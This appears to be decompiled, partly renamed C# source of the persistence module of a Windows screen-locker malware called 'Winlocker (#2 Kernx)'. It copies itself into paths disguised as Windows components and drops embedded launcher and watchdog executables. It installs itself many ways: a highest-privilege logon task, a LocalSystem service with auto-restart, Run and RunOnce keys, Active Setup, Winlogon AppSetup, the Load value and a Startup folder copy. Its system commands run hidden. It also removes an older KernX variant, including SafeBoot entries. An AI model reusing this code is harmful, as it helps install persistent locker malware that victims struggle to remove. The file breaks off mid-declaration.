using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using Microsoft.Win32;

// Token: 0x0200000F RID: 15
internal static class Persistence  // was 8618DB89
{
	// Token: 0x0600006A RID: 106
	[DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "MoveFileEx", SetLastError = true)]
	private static extern bool MoveFileEx(string existingFileName, string newFileName, uint flags);  // was F8BA1F81

	// Token: 0x0600006B RID: 107
	[DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "CreateHardLink", SetLastError = true)]
	private static extern bool CreateHardLink(string fileName, string existingFileName, IntPtr securityAttributes);  // was FFA182AE

	// Token: 0x0600006C RID: 108 RVA: 0x0016ECC0 File Offset: 0x0016D0C0
	public static void DropFiles()  // was BD2E3095
	{
		string selfPath = CallProxy.Targets[311 /*Application.ExecutablePath*/]();
		Persistence.LinkOrCopySelf(selfPath, "C:\\ProgramData\\Microsoft\\Windows\\WinHost", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe");
		Persistence.LinkOrCopySelf(selfPath, CallProxy.Targets[111 /*Path.GetDirectoryName*/]("C:\\Windows\\Temp\\winhostsvc.exe"), "C:\\Windows\\Temp\\winhostsvc.exe");
		Persistence.LinkOrCopySelf(selfPath, CallProxy.Targets[111 /*Path.GetDirectoryName*/]("C:\\ProgramData\\Microsoft\\Windows\\winhost.exe"), "C:\\ProgramData\\Microsoft\\Windows\\winhost.exe");
		string selfDirectory = PathShim.GetDirectoryName(selfPath);
		Persistence.DropPayload(selfDirectory, "launcher.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winsvc.exe", "Winlocker___2_Kernx_.Payload.launcher.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost");
		Persistence.DropPayload(selfDirectory, "watchdog.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostctl.exe", "Winlocker___2_Kernx_.Payload.watchdog.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost");
		Persistence.DropPayload(selfDirectory, "watchdog2.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostmon.exe", "Winlocker___2_Kernx_.Payload.watchdog2.exe", "C:\\ProgramData\\Microsoft\\Windows\\WinHost");
	}

	// Token: 0x0600006D RID: 109 RVA: 0x0016ED80 File Offset: 0x0016D180
	private static void DropPayload(string sourceDirectory, string localFileName, string targetPath, string resourceName, string targetDirectory)  // was 22BB70B2
	{
		try
		{
			string localCopy = CallProxy.Targets[306 /*Path.Combine*/](sourceDirectory, localFileName);
			if (CallProxy.Targets[303 /*File.Exists*/](localCopy))
			{
				Persistence.CopyIfDifferent(localCopy, targetDirectory, targetPath);
			}
			else
			{
				byte[] payloadBytes = Program.ReadEmbeddedResource(resourceName);
				if (payloadBytes != null && payloadBytes.Length != 0)
				{
					if (!FileShim.Exists(targetPath) || CallProxy.Targets[170 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](targetPath)) != (long)payloadBytes.Length)
					{
						DirectoryShim.CreateDirectory(targetDirectory);
						string tempPath = CallProxy.Targets[2 /*Concat2*/](targetPath, ".tmp");
						CallProxy.Targets[200 /*File.WriteAllBytes*/](tempPath, payloadBytes);
						try
						{
							if (CallProxy.Targets[303 /*File.Exists*/](targetPath))
							{
								CallProxy.Targets[15 /*File.Delete*/](targetPath);
							}
						}
						catch
						{
						}
						FileShim.Move(tempPath, targetPath);
					}
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x0600006E RID: 110 RVA: 0x0016EEC0 File Offset: 0x0016D2C0
	private static void LinkOrCopySelf(string sourcePath, string targetDirectory, string targetPath)  // was 820020A3
	{
		try
		{
			CallProxy.Targets[260 /*Directory.CreateDirectory*/](targetDirectory);
			if (!CallProxy.Targets[303 /*File.Exists*/](targetPath) || CallProxy.Targets[289 /*long !=*/](CallProxy.Targets[34 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](sourcePath)), CallProxy.Targets[34 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](targetPath))))
			{
				try
				{
					if (CallProxy.Targets[303 /*File.Exists*/](targetPath))
					{
						CallProxy.Targets[15 /*File.Delete*/](targetPath);
					}
				}
				catch
				{
				}
				if (!Persistence.CreateHardLink(targetPath, sourcePath, CallProxy.Targets[243 /*IntPtr.Zero*/]()))
				{
					if (Persistence.IsSamePath(sourcePath, "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe") || !CallProxy.Targets[303 /*File.Exists*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe") || !Persistence.CreateHardLink(targetPath, "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe", CallProxy.Targets[243 /*IntPtr.Zero*/]()))
					{
						FileShim.Copy(sourcePath, targetPath, true);
					}
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x0600006F RID: 111 RVA: 0x0016F044 File Offset: 0x0016D444
	private static bool IsSamePath(string pathA, string pathB)  // was 6F0681B6
	{
		bool result;
		try
		{
			result = CallProxy.Targets[150 /*String.Equals(cmp)*/](CallProxy.Targets[453 /*Path.GetFullPath*/](pathA), CallProxy.Targets[453 /*Path.GetFullPath*/](pathB), StringComparison.OrdinalIgnoreCase);
		}
		catch
		{
			result = false;
		}
		return result;
	}

	// Token: 0x06000070 RID: 112 RVA: 0x0016F0B0 File Offset: 0x0016D4B0
	private static void CopyIfDifferent(string sourcePath, string targetDirectory, string targetPath)  // was 09BADCB4
	{
		try
		{
			CallProxy.Targets[260 /*Directory.CreateDirectory*/](targetDirectory);
			if (!CallProxy.Targets[303 /*File.Exists*/](targetPath) || CallProxy.Targets[289 /*long !=*/](CallProxy.Targets[34 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](sourcePath)), CallProxy.Targets[34 /*FileInfo.Length*/](CallProxy.Targets[116 /*new FileInfo*/](targetPath))))
			{
				CallProxy.Targets[341 /*File.Copy*/](sourcePath, targetPath, true);
			}
		}
		catch
		{
		}
	}

	// Token: 0x06000071 RID: 113 RVA: 0x0000235B File Offset: 0x0000075B
	public static void InstallNormal()  // was 448BD896
	{
		Persistence.CreateScheduledTask();
		Persistence.InstallService();
		Persistence.WriteRunValues();
	}

	// Token: 0x06000072 RID: 114 RVA: 0x0000236C File Offset: 0x0000076C
	public static void InstallSafeMode()  // was BF0DEE9C
	{
		Persistence.InstallService();
		Persistence.WriteRunValues();
	}

	// Token: 0x06000073 RID: 115 RVA: 0x0016F17C File Offset: 0x0016D57C
	private static void CreateScheduledTask()  // was FDBF19BA
	{
		string quotedExePath = "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"";
		Persistence.RunHidden("schtasks.exe", CallProxy.Targets[39 /*Concat3*/]("/create /sc onlogon /tn \"WindowsHostMaintenance\" /tr ", quotedExePath, " /rl highest /f"));
	}

	// Token: 0x06000074 RID: 116 RVA: 0x0016F1B4 File Offset: 0x0016D5B4
	private static void WriteRunValues()  // was E2106DBE
	{
		string quotedExePath = "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"";
		Persistence.WriteRunValue(CallProxy.Targets[258 /*Registry.LocalMachine*/](), quotedExePath);
		Persistence.WriteRunValue(CallProxy.Targets[28 /*Registry.CurrentUser*/](), quotedExePath);
	}

	// Token: 0x06000075 RID: 117 RVA: 0x0016F1F4 File Offset: 0x0016D5F4
	public static void InstallService()  // was 6A28ED25
	{
		try
		{
			if (CallProxy.Targets[303 /*File.Exists*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe"))
			{
				string binPath = "\"\\\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\\\" --service\"";
				Persistence.RunHidden("sc.exe", CallProxy.Targets[39 /*Concat3*/]("create WinHostSvc binPath= ", binPath, " start= auto DisplayName= \"Windows Host Service\""));
				Persistence.RunHidden("sc.exe", CallProxy.Targets[39 /*Concat3*/]("config WinHostSvc binPath= ", binPath, " start= auto obj= LocalSystem DisplayName= \"Windows Host Service\""));
				Persistence.RunHidden("sc.exe", "description WinHostSvc \"Обеспечивает поддержку узловых процессов и системных компонентов Windows.\"");
				Persistence.RunHidden("sc.exe", "failure WinHostSvc reset= 86400 actions= restart/5000/restart/5000/restart/5000");
				Persistence.RunHidden("sc.exe", "start WinHostSvc");
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("service install failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
	}

	// Token: 0x06000076 RID: 118 RVA: 0x00002378 File Offset: 0x00000778
	public static void RemoveService()  // was D18F9323
	{
		Persistence.RunHidden("sc.exe", "stop WinHostSvc");
		Persistence.RunHidden("sc.exe", "delete WinHostSvc");
	}

	// Token: 0x06000077 RID: 119 RVA: 0x0016F2F0 File Offset: 0x0016D6F0
	public static void WriteRunOnce()  // was 693A20BC
	{
		try
		{
			string quotedExePath = "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"";
			using (RegistryKey runOnceKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
			{
				if (runOnceKey != null)
				{
					CallProxy.Targets[83 /*SetValue*/](runOnceKey, "*!WinHostSvc", quotedExePath, RegistryValueKind.String);
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x06000078 RID: 120 RVA: 0x0016F39C File Offset: 0x0016D79C
	public static void InstallSecondaryAutoruns()  // was 738AE990
	{
		try
		{
			using (RegistryKey activeSetupKey1 = CallProxy.Targets[265 /*CreateSubKey*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{4A2CF1A3-BE45-4B1C-9E2D-6F1A2B3C4D5E}"))
			{
				if (activeSetupKey1 != null)
				{
					CallProxy.Targets[83 /*SetValue*/](activeSetupKey1, "", "Windows Host Service", RegistryValueKind.String);
				}
				if (activeSetupKey1 != null)
				{
					CallProxy.Targets[83 /*SetValue*/](activeSetupKey1, "StubPath", "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"", RegistryValueKind.String);
				}
				if (activeSetupKey1 != null)
				{
					CallProxy.Targets[83 /*SetValue*/](activeSetupKey1, "Version", "1,0,0,0", RegistryValueKind.String);
				}
			}
			using (RegistryKey winlogonKey = RegistryKeyShim.OpenSubKey(RegistryShim.GetLocalMachine(), "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", true))
			{
				string existingAppSetup;
				if (winlogonKey == null)
				{
					existingAppSetup = null;
				}
				else
				{
					object appSetupRaw = RegistryKeyShim.GetValue(winlogonKey, "AppSetup");
					existingAppSetup = ((appSetupRaw != null) ? ObjectShim.ToString(appSetupRaw) : null);
				}
				string appSetupValue = existingAppSetup ?? "";
				if (!CallProxy.Targets[218 /*String.Contains*/](appSetupValue, "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe") && winlogonKey != null)
				{
					RegistryKeyShim.SetValue(winlogonKey, "AppSetup", CallProxy.Targets[109 /*IsNullOrEmpty*/](appSetupValue) ? "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe" : StringShim.Concat(StringShim.TrimChars(appSetupValue, new char[] { ',' }), ",C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe"), RegistryValueKind.String);
				}
			}
		}
		catch
		{
		}
		try
		{
			using (RegistryKey windowsKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", true))
			{
				if (windowsKey != null)
				{
					CallProxy.Targets[83 /*SetValue*/](windowsKey, "Load", "C:\\Windows\\Temp\\winhostsvc.exe", RegistryValueKind.String);
				}
			}
			using (RegistryKey runOnceKey = RegistryKeyShim.OpenSubKey(RegistryShim.GetLocalMachine(), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
			{
				if (runOnceKey != null)
				{
					CallProxy.Targets[83 /*SetValue*/](runOnceKey, "*!WinHostTemp", "\"C:\\Windows\\Temp\\winhostsvc.exe\"", RegistryValueKind.String);
				}
			}
		}
		catch
		{
		}
		try
		{
			using (RegistryKey activeSetupKey2 = CallProxy.Targets[265 /*CreateSubKey*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{7F3C2D1A-8B4E-4F9C-A0D2-9E8D7C6B5A49}"))
			{
				if (activeSetupKey2 != null)
				{
					CallProxy.Targets[83 /*SetValue*/](activeSetupKey2, "", "Windows Host Agent", RegistryValueKind.String);
				}
				if (activeSetupKey2 != null)
				{
					CallProxy.Targets[83 /*SetValue*/](activeSetupKey2, "StubPath", "\"C:\\ProgramData\\Microsoft\\Windows\\winhost.exe\"", RegistryValueKind.String);
				}
				if (activeSetupKey2 != null)
				{
					CallProxy.Targets[83 /*SetValue*/](activeSetupKey2, "Version", "1,0,0,0", RegistryValueKind.String);
				}
			}
			using (RegistryKey runKey = RegistryKeyShim.OpenSubKey(RegistryShim.GetLocalMachine(), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
			{
				if (runKey != null)
				{
					CallProxy.Targets[83 /*SetValue*/](runKey, "WinHostAgent", "\"C:\\ProgramData\\Microsoft\\Windows\\winhost.exe\"", RegistryValueKind.String);
				}
			}
		}
		catch
		{
		}
		try
		{
			Persistence.LinkOrCopySelf("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe", CallProxy.Targets[111 /*Path.GetDirectoryName*/]("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\winhost.exe"), "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\winhost.exe");
		}
		catch
		{
		}
	}

	// Token: 0x06000079 RID: 121 RVA: 0x0016F7E8 File Offset: 0x0016DBE8
	public static void RemoveSecondaryAutoruns()  // was A239698B
	{
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{4A2CF1A3-BE45-4B1C-9E2D-6F1A2B3C4D5E}", false);
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{7F3C2D1A-8B4E-4F9C-A0D2-9E8D7C6B5A49}", false);
		}
		catch
		{
		}
		try
		{
			using (RegistryKey winlogonKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", true))
			{
				object appSetupText;
				if (winlogonKey == null)
				{
					appSetupText = null;
				}
				else
				{
					object appSetupRaw = RegistryKeyShim.GetValue(winlogonKey, "AppSetup");
					appSetupText = ((appSetupRaw != null) ? ObjectShim.ToString(appSetupRaw) : null);
				}
				string cleanedAppSetup = StringShim.TrimChars(StringShim.Replace(StringShim.Replace(StringShim.Replace(appSetupText ?? "", ",C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe", ""), "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe,", ""), "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe", ""), new char[] { ',' });
				if (winlogonKey != null)
				{
					CallProxy.Targets[83 /*SetValue*/](winlogonKey, "AppSetup", cleanedAppSetup, RegistryValueKind.String);
				}
			}
		}
		catch
		{
		}
		try
		{
			using (RegistryKey windowsKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", true))
			{
				if (windowsKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](windowsKey, "Load", false);
				}
			}
		}
		catch
		{
		}
		try
		{
			using (RegistryKey runOnceTempKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
			{
				if (runOnceTempKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](runOnceTempKey, "*!WinHostTemp", false);
				}
			}
		}
		catch
		{
		}
		try
		{
			using (RegistryKey runKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
			{
				if (runKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](runKey, "WinHostAgent", false);
				}
			}
		}
		catch
		{
		}
		try
		{
			using (RegistryKey runOnceWatchdogKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
			{
				if (runOnceWatchdogKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](runOnceWatchdogKey, "*!WinHostCtl", false);
				}
				if (runOnceWatchdogKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](runOnceWatchdogKey, "*!WinHostMon", false);
				}
			}
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\winhost.exe");
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\Windows\\Temp\\winhostsvc.exe");
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\ProgramData\\Microsoft\\Windows\\winhost.exe");
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostctl.exe");
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostmon.exe");
		}
		catch
		{
		}
		Persistence.RemoveLegacyArtifacts();
	}

	// Token: 0x0600007A RID: 122 RVA: 0x0016FD28 File Offset: 0x0016E128
	private static void RemoveLegacyArtifacts()  // was C0A02189
	{
		Persistence.RemoveLegacyService();
		Persistence.RemoveLegacySafeBootKeys();
		Persistence.RunHidden("schtasks.exe", "/delete /tn \"WindowsKernelHost\" /f");
		foreach (RegistryKey kernxHive in new RegistryKey[]
		{
			CallProxy.Targets[258 /*Registry.LocalMachine*/](),
			CallProxy.Targets[28 /*Registry.CurrentUser*/]()
		})
		{
			try
			{
				CallProxy.Targets[459 /*DeleteSubKeyTree*/](kernxHive, "SOFTWARE\\KernX", false);
			}
			catch
			{
			}
		}
		foreach (RegistryKey runHive in new RegistryKey[]
		{
			CallProxy.Targets[258 /*Registry.LocalMachine*/](),
			CallProxy.Targets[28 /*Registry.CurrentUser*/]()
		})
		{
			try
			{
				using (RegistryKey runKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](runHive, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
				{
					foreach (string runValueName in Persistence.LegacyRunValueNames)
					{
						if (runKey != null)
						{
							CallProxy.Targets[33 /*DeleteValue*/](runKey, runValueName, false);
						}
					}
				}
			}
			catch
			{
			}
		}
		try
		{
			using (RegistryKey runOnceKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
			{
				foreach (string runOnceValueName in Persistence.LegacyRunOnceValueNames)
				{
					if (runOnceKey != null)
					{
						CallProxy.Targets[33 /*DeleteValue*/](runOnceKey, runOnceValueName, false);
					}
				}
			}
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{4A2CF1A3-BE45-4B1C-9E2D-000000KR0000}", false);
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{7F3C2D1A-8B4E-4F9C-A0D2-111111KR0001}", false);
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\Windows\\Temp\\WinKernelHost.exe");
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[15 /*File.Delete*/]("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\WinKernX.exe");
		}
		catch
		{
		}
		try
		{
			if (CallProxy.Targets[114 /*Directory.Exists*/]("C:\\ProgramData\\KernX"))
			{
				CallProxy.Targets[262 /*Directory.Delete(recursive)*/]("C:\\ProgramData\\KernX", true);
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy dir cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
	}

	// Token: 0x0600007B RID: 123 RVA: 0x00002398 File Offset: 0x00000798
	private static void RemoveLegacyService()  // was 611DC6BC
	{
		Persistence.RunHidden("sc.exe", "stop KernXService");
		Persistence.RunHidden("sc.exe", "delete KernXService");
	}

	// Token: 0x0600007C RID: 124 RVA: 0x00170100 File Offset: 0x0016E500
	private static void RemoveLegacySafeBootKeys()  // was 6C088124
	{
		foreach (string safeBootKey in new string[] { "SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Minimal", "SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Network" })
		{
			foreach (string entryName in new string[] { "KernXService", "Winlocker (#2 Kernx)" })
			{
				try
				{
					CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), CallProxy.Targets[39 /*Concat3*/](safeBootKey, "\\", entryName), false);
				}
				catch (Exception ex)
				{
					Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy safeboot cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
				}
			}
		}
	}

	// Token: 0x0600007D RID: 125 RVA: 0x00170200 File Offset: 0x0016E600
	public static void DeleteInstallFolder()  // was 8E0782B2
	{
		try
		{
			if (CallProxy.Targets[114 /*Directory.Exists*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost"))
			{
				string ownExePath = PathShim.GetFullPath(ApplicationShim.GetExecutablePath());
				foreach (string filePath in CallProxy.Targets[197 /*EnumerateFiles(recursive)*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost", "*", SearchOption.AllDirectories))
				{
					if (CallProxy.Targets[150 /*String.Equals(cmp)*/](CallProxy.Targets[453 /*Path.GetFullPath*/](filePath), ownExePath, StringComparison.OrdinalIgnoreCase))
					{
						Persistence.DeleteAtReboot(filePath);
					}
					else
					{
						try
						{
							CallProxy.Targets[15 /*File.Delete*/](filePath);
						}
						catch
						{
						}
					}
				}
				try
				{
					CallProxy.Targets[262 /*Directory.Delete(recursive)*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost", true);
				}
				catch
				{
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x0600007E RID: 126 RVA: 0x00004E18 File Offset: 0x00003218
	private static void DeleteAtReboot(string path)  // was B229F799
	{
		try
		{
			Persistence.MoveFileEx(path, null, 4U);
		}
		catch
		{
		}
	}

	// Token: 0x0600007F RID: 127 RVA: 0x00170334 File Offset: 0x0016E734
	public static void RemoveAutoruns()  // was C829D617
	{
		Persistence.RunHidden("schtasks.exe", "/delete /tn \"WindowsHostMaintenance\" /f");
		Persistence.DeleteRunValue(CallProxy.Targets[258 /*Registry.LocalMachine*/]());
		Persistence.DeleteRunValue(CallProxy.Targets[28 /*Registry.CurrentUser*/]());
		try
		{
			using (RegistryKey runOnceKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
			{
				if (runOnceKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](runOnceKey, "*!WinHostSvc", false);
				}
			}
		}
		catch
		{
		}
		Persistence.RemoveSecondaryAutoruns();
	}

	// Token: 0x06000080 RID: 128 RVA: 0x00170414 File Offset: 0x0016E814
	private static void WriteRunValue(RegistryKey hive, string command)  // was 3C1DCEBB
	{
		try
		{
			using (RegistryKey runKey = CallProxy.Targets[265 /*CreateSubKey*/](hive, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"))
			{
				if (runKey != null)
				{
					CallProxy.Targets[83 /*SetValue*/](runKey, "WinHostSvc", command, RegistryValueKind.String);
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x06000081 RID: 129 RVA: 0x001704A8 File Offset: 0x0016E8A8
	private static void DeleteRunValue(RegistryKey hive)  // was A017283E
	{
		try
		{
			using (RegistryKey runKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](hive, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
			{
				if (runKey != null)
				{
					CallProxy.Targets[33 /*DeleteValue*/](runKey, "WinHostSvc", false);
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x06000082 RID: 130 RVA: 0x0017053C File Offset: 0x0016E93C
	private static void RunHidden(string fileName, string arguments)  // was 2FAEFD00
	{
		try
		{
			object startInfo = CallProxy.Targets[189 /*new ProcessStartInfo*/]();
			ProcessStartInfoShim.SetFileName(startInfo, fileName);
			ProcessStartInfoShim.SetArguments(startInfo, arguments);
			ProcessStartInfoShim.SetCreateNoWindow(startInfo, true);
			ProcessStartInfoShim.SetUseShellExecute(startInfo, false);
			ProcessStartInfoShim.SetWindowStyle(startInfo, ProcessWindowStyle.Hidden);
			using (Process process = ProcessShim.Start(startInfo))
			{
				if (process != null)
				{
					CallProxy.Targets[386 /*WaitForExit*/](process, 5000);
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x04000074 RID: 116
	private const uint MoveFileDelayUntilReboot = 4U;  // was 6AA01432

	// Token: 0x04000075 RID: 117
	public const string InstallDirectory = "C:\\ProgramData\\Microsoft\\Windows\\WinHost";  // was 51B0F187

	// Token: 0x04000076 RID: 118
	public const string MainExePath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe";  // was 27968BB9

	// Token: 0x04000077 RID: 119
	public const string TempExePath = "C:\\Windows\\Temp\\winhostsvc.exe";  // was 65AA6E0D

	// Token: 0x04000078 RID: 120
	public const string ProgramDataExePath = "C:\\ProgramData\\Microsoft\\Windows\\winhost.exe";  // was 5A19D527

	// Token: 0x04000079 RID: 121
	public const string LauncherPath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winsvc.exe";  // was 1D8DC897

	// Token: 0x0400007A RID: 122
	public const string WatchdogPath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostctl.exe";  // was B42877A2

	// Token: 0x0400007B RID: 123
	public const string Watchdog2Path = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhostmon.exe";  // was C1A616AE

	// Token: 0x0400007C RID: 124
	public const string TaskName = "WindowsHostMaintenance";  // was 4F0102B7

	// Token: 0x0400007D RID: 125
	public const string ServiceName = "WinHostSvc";  // was 4B97B1AD

	// Token: 0x0400007E RID: 126
	internal const string WatchdogProcessName = "winhostctl";  // was 88266F12

	// Token: 0x0400007F RID: 127
	internal const string Watchdog2ProcessName = "winhostmon";  // was 1297AB1C

	// Token: 0x04000080 RID: 128
	private const string ActiveSetupKeyService = "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{4A2CF1A3-BE45-4B1C-9E2D-6F1A2B3C4D5E}";  // was F9A32181

	// Token: 0x04000081 RID: 129
	private const string ActiveSetupKeyAgent = "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{7F3C2D1A-8B4E-4F9C-A0D2-9E8D7C6B5A49}";  // was 9316DB3B

	// Token: 0x04000082 RID: 130
	private const string StartupFolderExePath = "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\winhost.exe";  // was 951C8C80

	// Token: 0x04000083 RID: 131
	private const string LegacyDirectory = "C:\\ProgramData\\KernX";  // was 5A029609

	// Token: 0x04000084 RID: 132
	private const string LegacyTempExePath = "C:\\Windows\\Temp\\WinKernelHost.exe";  // was DD29713B

	// Token: 0x04000085 RID: 133
	private const string LegacyStartupExePath = "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\WinKernX.exe";  // was 0D9CFCBF

	// Token: 0x04000086 RID: 134
	private const string LegacyTaskName = "WindowsKernelHost";  // was 3F3CC39B

	// Token: 0x04000087 RID: 135
	private const string LegacyActiveSetupKey1 = "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{4A2CF1A3-BE45-4B1C-9E2D-000000KR0000}";  // was 990EED24

	// Token: 0x04000088 RID: 136
	private const string LegacyActiveSetupKey2 = "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{7F3C2D1A-8B4E-4F9C-A0D2-111111KR0001}";  // was 8E172A33

	// Token: 0x04000089 RID: 137
	private const string LegacyServiceName = "KernXService";  // was 7635972F

	// Token: 0x0400008A RID: 138
	private const string LegacyRegistryKey = "SOFTWARE\\KernX";  // was 9B912230

	// Token: 0x0400008B RID: 139
